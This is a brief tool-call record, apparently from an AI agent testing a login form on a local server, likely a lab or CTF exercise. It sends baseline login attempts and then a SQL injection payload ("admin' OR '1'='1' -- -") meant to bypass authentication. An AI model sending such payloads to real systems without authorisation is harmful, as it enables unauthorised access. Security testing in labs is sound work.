# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_bad_username","params":{"form":{"password":"12345678","submit":"submit","username":"zzzznotexist"},"max-body-size":2048,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"基线：不存在用户名，观察 JSON response 字段","tool_name":"do_http_request"},{"identifier":"login_bad_password","params":{"form":{"password":"wrongpass123","submit":"submit","username":"admin"},"max-body-size":2048,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"基线：已知可能存在的 admin 用户错误密码","tool_name":"do_http_request"},{"identifier":"login_sqli_tautology","params":{"form":{"password":"wrongpass123","submit":"submit","username":"admin' OR '1'='1' -- -"},"max-body-size":2048,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"布尔真条件尝试绕过登录","tool_name":"do_http_request"}],"identifier":"login_baseline_and_inject"}
```

